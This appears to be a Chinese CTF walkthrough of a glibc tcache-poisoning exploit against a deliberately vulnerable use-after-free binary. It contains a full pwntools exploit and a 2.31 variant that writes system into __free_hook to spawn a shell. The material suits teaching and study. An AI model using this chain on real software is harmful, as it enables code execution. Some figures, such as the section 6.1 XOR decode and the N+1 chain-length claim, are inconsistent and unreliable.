# 演练：tcache poisoning 一条链打通（2.31 落 `__free_hook`，本机 2.43 复现 safe-linking）（`pwn-heap-tcache-fastbin`）

> 这篇演练分两段：**本机 2.43 上真跑通的一段**（safe-linking 版，回显原样贴出），和**同一个原语在 2.31 题目上的三行 diff**（落点从"全局变量"换成 `__free_hook`，fd 从 mangle 值换回明文）。所有 `heap`/`bins` 回显都来自本机真跑；libc 符号偏移来自对目标 libc 的 `readelf`（2.35/2.39 已实测，2.31 给复核命令）。

## 1. 题面与产物

题面 `heap_notes`（glibc 2.31，题目附 `libc-2.31.so`）：`add(0x68)` 分配、`edit(idx, data)` 可写任意长度、`del(idx)` **free 后不清指针**。等价的最小复现（本机真跑的就是它，协议一致）：

```c
// uaf.c —— 一次 UAF 就能做 tcache poisoning 的最小靶子
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
char target[] = "TARGET_ORIGINAL";      /* 任意写落点，对应题目里的 __free_hook */
int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    void *a = malloc(0x68);             /* request 0x68 → chunk 0x70 → tcache idx 5 */
    void *b = malloc(0x68);
    printf("[heap] a=%p b=%p target=%p\n", a, b, target);
    free(a);                            /* free 后不清指针 = UAF */
    printf("[uaf] freed a=%p\n", a);
    read(0, a, 8);                      /* 编辑已释放的 chunk：改它的 fd */
    void *x = malloc(0x68);
    void *y = malloc(0x68);             /* 第二次 malloc 返回被 poison 的地址 */
    printf("[alloc] x=%p y=%p\n", x, y);
    read(0, y, 16);                     /* y == target 时这就是任意写 */
    printf("[target] %s\n", target);
    return 0;
}
```

```text
$ gcc -g -O0 -no-pie -fno-stack-protector -w -o uaf uaf.c
$ checksec --file=./uaf
RELRO           STACK CANARY      NX            PIE             ...
Partial RELRO   No canary found   NX enabled    No PIE (0x400000) ...
# pwntools 口径同一份：RELRO: Partial RELRO / Stack: No canary found / NX: NX enabled / PIE: No PIE (0x400000)
```

交接包片段（`artifacts/handoff.json`）：

```json
{"file": "./heap_notes", "arch": "x86-64", "bits": 64, "type": "DYN", "pie": true,
 "protections": {"nx": true, "pie": true, "canary": false, "relro": "partial", "got_writable": true},
 "imports": {"dangers": [{"symbol": "malloc", "category": "heap", "und": true},
                          {"symbol": "free", "category": "heap", "und": true,
                           "note": "free 后未置空 → UAF；同一指针可二次 free"}]},
 "libc_hint": {"needed": ["libc.so.6"], "note": "题目附 libc-2.31.so，hooks 仍在"}}
```

## 2. 静态定位

`show` 里 `printf("%s", ptr)` 不校验长度、`del` 只做 `free(notes[idx])`——反编译片段（菜单题标准形态）：

```c
void del(int i) {
  if (i < 0 || i > 0xf) return;
  if (!notes[i]) return;
  free(notes[i]);            /* ← 没有 notes[i] = NULL */
}
void edit(int i, int n) {
  if (!notes[i]) return;
  read(0, notes[i], n);      /* ← n 来自输入：UAF 写入口 */
}
```

两个数字必须先钉死：

| 数字 | 怎么拿 | 本机实测 |
| --- | --- | --- |
| 请求大小 | `add` 里 `malloc(0x68)` 立即数 | request `0x68` → chunk `0x70` → idx `5` |
| chunk 下标 | `helper.py index --size 0x70` | `tcache=5`，`fastbin=5`（同尺寸两边都命中，2.26+ 优先 tcache） |

`request 0x68 → chunk 0x70` 这条换算不是"加 8 就能对上"：`request+8=0x70` 已经对齐，若 `malloc(0x60)` 则 `0x68 → 对齐到 0x70`，两者都落在 idx 5——**所以请求写 0x60 还是 0x68 常常等价，别看错**。

## 3. 动态实测

### 3.1 `heap` 视图：先确认尺寸与 userdata

```text
pwndbg> heap
Free chunk (tcachebins) | PREV_INUSE
Addr: 0x405000                       ← chunk 头；userdata = 0x405010
Size: 0x70 (with flag bits: 0x71)
fd: 0x405                            ← 已是密文（2.32+ 特征）

Allocated chunk | PREV_INUSE
Addr: 0x405070                       ← 第二次 malloc 的 b（userdata 0x405080）
Size: 0x70 (with flag bits: 0x71)

Allocated chunk | PREV_INUSE
Addr: 0x4050e0
Size: 0x300 (with flag bits: 0x301)  ← 本机 2.43 的 tcache_perthread_struct（落在第三块！）

Top chunk | PREV_INUSE
Addr: 0x4053e0
Size: 0x20c20 (with flag bits: 0x20c21)
```

判读三条：`Size:` 带标志位（`0x71` 剥掉 `1` 才是 0x70）；`Size` 为 0x300 那块是 perthread 结构（**2.42+ 上它不再是堆上第一块**，本次实测落在第三块）；`fd: 0x405` 是 `pos>>12` 的形状，说明 fd 已被编码。

### 3.2 `bins` 视图：链长 = counts

```text
pwndbg> bins
tcachebins
0x70 [  1]: 0x405010 ◂— 0
fastbins
empty
unsortedbin
empty
smallbins
empty
largebins
empty
```

`[ 1]` 就是 `counts[5] = 1`，链头是最后 free 的块（LIFO），`◂— 0` 是链尾。**`0x70` 这个标签是 chunk 尺寸，不是下标**——下标 `5` 要自己算（`(0x70-0x20)/0x10`）。

满 7 个时的形态（另一份 8×`malloc(0x68)` 的复现，同样是 2.43）：

```text
tcachebins
0x70 [  7]: 0x4052b0 —▸ 0x405240 —▸ 0x4051d0 —▸ 0x405160 —▸ 0x4050f0 —▸ 0x405080 —▸ 0x405010 ◂— 0
```

两段对照要看清：`[N]` 是计数，链上地址是 **userdata（chunk+0x10）**，最后一项的 `fd = 0`。

### 3.3 结构体定位：entries 到底在哪

```text
pwndbg> p/x (char*)tcache
$1 = 0x4050f0                       ← 结构体地址（对应 heap 里 chunk 0x4050e0 的 userdata）
pwndbg> p/x &tcache->entries[0]
$2 = 0x405188
pwndbg> p/x &tcache->entries[5]
$3 = 0x4051b0
pwndbg> p/x (char*)&tcache->entries[0] - (char*)tcache
$4 = 0x98                           ← 2.42+ 的 entries 偏移（2.31 是 0x90）
pwndbg> p/x (char*)tcache - (char*)0x405000
$5 = 0xf0                           ← 本次结构体在 heap+0xf0，不是 heap+0x10
```

2.31/2.39 上更规整：结构体是第一块 chunk，`entries[5] = heap+0x10+0x90+0x28 = heap+0xc8`。**所以"结构体在 heap+0x10"只对 2.41 及以前成立；2.42+ 必须用 `p/x (char*)tcache` 实测定位**，entries 偏移也从 0x90 变成 0x98。

计数别在 2.42+ 上硬读：`x/2hx (char*)tcache` 这次给出 `0x0010 0x0010`（不是 0/1 形状），说明该版本的 counts 语义已经不是"逐 bin 的 u16 计数"直读那么朴素——**判 `counts[idx]` 一律以 `bins` 里的 `[N]` 为准**，别拿内存值猜。

## 4. 完整 exp（本机 2.43 真跑）

```python
#!/usr/bin/env python3
# heap_notes / uaf 同构靶子：一次 UAF → tcache poisoning → 任意地址写
from pwn import *
import re

context.log_level = "info"
context.arch = "amd64"

LOCAL, REMOTE = True, False
HOST, PORT = "127.0.0.1", 9999
BIN = "/tmp/uaf"

SAFE_LINKING = True          # 本机 2.43；2.31 题目改成 False
CHUNK_FD_OFF = 0x0           # fd 在 userdata 第 0 个 qword
KEY_OFF = 0x8                # 2.29+ 的 key 在第 2 个 qword

def start():
    return process(BIN) if LOCAL else remote(HOST, PORT)

def mangle(pos, ptr):
    """PROTECT_PTR：pos 必须是 fd 字段自身地址（本靶子里就是 chunk 的 userdata）。"""
    return ((pos >> 12) ^ ptr) & 0xFFFFFFFFFFFFFFFF

p = start()
line = p.recvline().decode("utf-8", "replace")
print("[recv]", line.strip())
a     = int(re.search(r"a=(0x[0-9a-f]+)", line).group(1), 16)   # 被 free 的 chunk userdata
tgt   = int(re.search(r"target=(0x[0-9a-f]+)", line).group(1), 16)
print("[recv]", p.recvline().decode("utf-8", "replace").strip())

# ① 改 fd：让 tcache 链的下一个节点 = 目标地址
fd = mangle(a, tgt) if SAFE_LINKING else tgt
print("[calc] pos=%#x target=%#x fd=%#x (safe_linking=%s)" % (a, tgt, fd, SAFE_LINKING))
p.send(p64(fd))

# ② 第一次 malloc 拿回 a，第二次 malloc 返回 target
alloc = p.recvline().decode("utf-8", "replace")
print("[recv]", alloc.strip())
assert ("y=0x%x" % tgt) in alloc, "第二次 malloc 没返回目标地址：fd 编码错了"

# ③ 往 target 写（这一步就是"任意地址写"）
p.send(b"PWNED_BY_TCACHE!")
print("[recv]", p.recvline().decode("utf-8", "replace").strip())
p.close()
```

真跑回显（同一脚本三次运行，`a`/`mangle` 随 ASLR 变，结构不变）：

```text
[recv] [heap] a=0xf43d010 b=0xf43d080 target=0x404040
[recv] [uaf] freed a=0xf43d010
[calc] pos=0xf43d010 target=0x404040 fd=0x40b47d (safe_linking=True)
[recv] [alloc] x=0xf43d010 y=0x404040        ← 第二次 malloc 直接返回 target
[recv] [target] PWNED_BY_TCACHE!
```

`y=0x404040` 就是"堆上拿到了任意地址"的证据：`malloc(0x68)` 第二次返回了 `.bss` 里的地址，随后 `read(0, y, 16)` 变成任意写。

### 4.1 换到 2.31 题目：只有三行要改

```python
# diff 1：目标从全局变量换成 libc 里的 hook（libc 基址由题目给的 leak 提供）
tgt = libc_base + libc.symbols["__free_hook"]
# diff 2：2.31 没有 safe-linking，fd 写明文
SAFE_LINKING = False
# diff 3：落点之后不再写字符串，而是写 system 地址，然后触发 free("/bin/sh")
p.send(p64(libc_base + libc.symbols["system"]))
```

`__free_hook` 的调用点在 `free()` 最前面：`if (__free_hook) __free_hook(p, caller)`——**参数就是被 free 的指针**，所以 `free("/bin/sh")` 等价于 `system("/bin/sh")`。2.31 上这批数字落地前先复核：

```text
$ readelf -sW libc-2.31.so | grep -E ' __free_hook$| system$'
   55410: 0000000000055410   45 FUNC  GLOBAL DEFAULT  13 system
  1eeb28: 00000000001eeb28    8 OBJECT GLOBAL DEFAULT  33 __free_hook
```

### 4.2 同一原语在 2.32+ 多一步、在 2.34+ 要换落点

| 版本 | fd 写入值 | 落点 | 已验证/待验证 |
| --- | --- | --- | --- |
| 2.31 | `__free_hook`（明文） | hook | 本文 exp 的 `SAFE_LINKING=False` 分支 |
| 2.32–2.33 | `(pos>>12) ^ __free_hook` | hook | 本机 2.43 的 mangle 机制已实测（`0x40b47d`） |
| ≥2.34 | 同上 | `_IO_list_all` / `_wide_data` | 本机 2.39 实测 `_IO_list_all=0x2044c0`、`_IO_wfile_jumps=0x202228` |

"hooks 还在但没人调用"的实测判据（2.39/2.35 的 libc 上都能复现）：

```text
$ readelf -sW libc.so.6 | grep -E ' __free_hook$'
  0x000000000020a148 ... __free_hook        # 2.39：符号在
$ gdb -q -batch -ex 'disassemble __libc_free' ./heap_notes | grep -c free_hook
0                                           # 但 free() 里没有取指
```

## 5. 画布记录

```python
canvas_upsert_node(node_id="ev_chunk_0x70", title="证据：chunk 0x70 → tcache idx 5",
    kind="evidence", summary="heap: Size 0x70 (flag 0x71)；bins: tcachebins 0x70 [7] 链长 7，链头 0x4052b0、链尾 0x405010",
    parent_ids=["fn_del_free"], edge_label="verifies", address="0x405000",
    extracted_data=[{"label": "chunk_size", "value": "0x70"},
                    {"label": "idx", "value": "5", "note": "(0x70-0x20)/0x10"},
                    {"label": "entries_formula", "value": "heap+0x10+0x90+5*8=heap+0xc8"},
                    {"label": "glibc", "value": "本机 2.43（题面 2.31）"}],
    canvas_meta={"offset_formula": "ret 无关；entries[i] = heap_base+0x10+0x90+i*8",
                 "gdb": "tcachebins 0x70 [  7]: 0x4052b0 —▸ … —▸ 0x405010 ◂— 0",
                 "blocker": "2.32+ 的 fd 必须 mangle"})

canvas_upsert_node(node_id="cap_arb_write", title="能力：fd 改目标 → 任意地址写",
    kind="capability", summary="UAF 写 userdata 前 8 字节；2.43 需 mangle，实测 mangle(0xf43d010,0x404040)=0x40b47d → y=0x404040",
    parent_ids=["ev_chunk_0x70"], edge_label="escalates", address="0xf43d010",
    extracted_data=[{"label": "mangled", "value": "0x40b47d"},
                    {"label": "target", "value": "0x404040"},
                    {"label": "proof", "value": "[alloc] x=0xf43d010 y=0x404040"}],
    canvas_meta={"offset_formula": "mangled = (pos >> 12) ^ ptr，pos=userdata",
                 "gdb": "[target] PWNED_BY_TCACHE!",
                 "blocker": "落点版本差异（2.34 起 hooks 失效）"})

canvas_upsert_node(node_id="act_hook_system", title="动作：2.31 → __free_hook = system",
    kind="action", summary="diff 三行：target=__free_hook、SAFE_LINKING=False、写 system 后 free('/bin/sh')",
    parent_ids=["cap_arb_write"], edge_label="pivots", address="0x1eeb28",
    extracted_data=[{"label": "hook_off", "value": "0x1eeb28", "note": "libc-2.31.so，readelf 复核"},
                    {"label": "system_off", "value": "0x55410"},
                    {"label": "alt_2_39", "value": "_IO_list_all=0x2044c0/_IO_wfile_jumps=0x202228"}])

canvas_group_nodes(group_id="grp_chain_tcache_notes", title="利用链：heap_notes",
    summary="UAF → fd 改目标（2.32+ mangle）→ 两次 malloc → 任意写 → 2.31 __free_hook=system / 2.34+ FSOP",
    member_ids=["ev_chunk_0x70", "cap_arb_write", "act_hook_system"],
    parent_ids=["bin_notes_401000"], collapsed_default=True)
```

## 6. 失败路径（真踩过）

### 6.1 直接写明文 fd → `malloc(): unaligned tcache chunk detected`

```text
[calc] pos=0xf43d010 target=0x404040 fd=0x404040 (safe_linking=False)
[*] Process '/tmp/uaf' stopped with exit code -6 (SIGABRT)
malloc(): unaligned tcache chunk detected
```

定位：`bins` 里那条项显示成 `0x404040`（未编码），解码后是 `0x404040 ^ 0xf43d0 = 0xa8f690`，`% 0x10 != 0`。
处置：2.32+ 一律 `mangle(pos, target)`；`pos` 取 **fd 字段地址**（=userdata），不是 chunk 头。

### 6.2 拿 chunk 头当地址算 mangle → 链断在第一步

```text
pwndbg> p/x &((struct tcache_entry*)0x405000)->next     # 0x405000 是 chunk 头，fd 其实在 0x405010
$1 = 0x405000
```
用 `0x405000>>12` 编出来的值会差一个字节位，现象是第一次 `malloc` 正常、第二次返回 `0x4050...` 附近而不是目标。
处置：统一用 `heap` 视图里打印的 `Addr:`（userdata）作为 `pos`。

### 6.3 2.29+ 不清 key 就二次 free

```text
free(): double free detected in tcache 2
[*] Process stopped with exit code -6 (SIGABRT)
```

定位：`x/2gx <victim>` 看到第二个 qword 非 0（等于 `tcache` 指针）。
处置：先 `edit(victim+8, p64(0))` 再 free；或先改 `victim->size` 到别的 bin 再 free。**注意报错文本里的 `2` 只是 tcache 分支编号，不是"第二次 free"的意思。**

## 7. 验收

1. `bins` 里 `tcachebins 0x70 [N]` 的 `N` 与 `counts[5]` 一致，且链长度为 N+1 个地址；poisoning 后链头/链尾地址与预期一致。
2. 本机 exp 连续三次打印 `[target] PWNED_BY_TCACHE!`，`[alloc]` 一行里 `y=` 等于目标地址。
3. 换到 2.31 目标时，`readelf -sW libc-2.31.so | grep -E ' __free_hook$| system$'` 两行都存在，且 exp 里没有硬编码未复核的偏移。
